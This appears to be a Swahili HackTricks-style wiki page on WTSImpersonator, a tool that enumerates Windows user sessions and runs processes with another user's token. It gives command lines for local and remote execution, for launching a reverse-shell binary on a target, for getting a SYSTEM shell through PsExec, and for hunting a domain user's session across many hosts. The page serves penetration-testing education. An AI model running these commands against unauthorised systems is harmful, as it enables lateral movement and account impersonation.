# <span class="translation-source-anchor" id="wts-impersonator"></span>Mwigaji wa WTS

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, iliyoundwa na Omri Baso, hutumia API za Windows Terminal Services zinazopatikana kupitia bomba la RPC lenye jina `\\pipe\LSM_API_service` ili kuorodhesha vipindi vya watumiaji walioingia na kuanzisha mchakato kwa kutumia tokeni ya mtumiaji aliyechaguliwa. Inasaidia kuorodhesha na kutekeleza shughuli kwenye kompyuta ya ndani, pamoja na utiririshaji wa kazi wa mbali unaotegemea huduma.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Utendaji mkuu

Mtiririko wake wa utekelezaji wa ndani hutumia mfuatano ufuatao wa API:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Moduli na matumizi

- **Orodhesha watumiaji:** Zana hii inaweza kuorodhesha vipindi kwenye seva pangishi ya ndani au ya mbali.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Kwa seva pangishi ya mbali, bainisha anwani ya IP au jina la seva pangishi:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Tekeleza amri:** Moduli za `exec` na `exec-remote` zinahitaji muktadha wa huduma. Microsoft inaeleza kuwa `WTSQueryUserToken` inahitaji mpigaji aendeshe kama `LocalSystem` akiwa na ruhusa ya `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Utekelezaji wa amri za ndani:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec inaweza kuanzisha kidokezo cha amri cha `LocalSystem` kwa ajili ya majaribio:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Utekelezaji wa amri za mbali:** Hali ya mbali huunda huduma kwenye lengwa kwa mtiririko wa kazi unaofanana na PsExec, hivyo inahitaji ruhusa za kusakinisha na kuanzisha huduma hiyo.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Utafutaji wa watumiaji:** Moduli ya `user-hunter` hutafuta katika orodha ya seva pangishi kipindi cha mtumiaji aliyetajwa na kujaribu kutekeleza programu iliyotolewa katika muktadha huo.<sup>[[1]](#references)</sup>
  - Mfano wa matumizi:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: kitendakazi cha `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
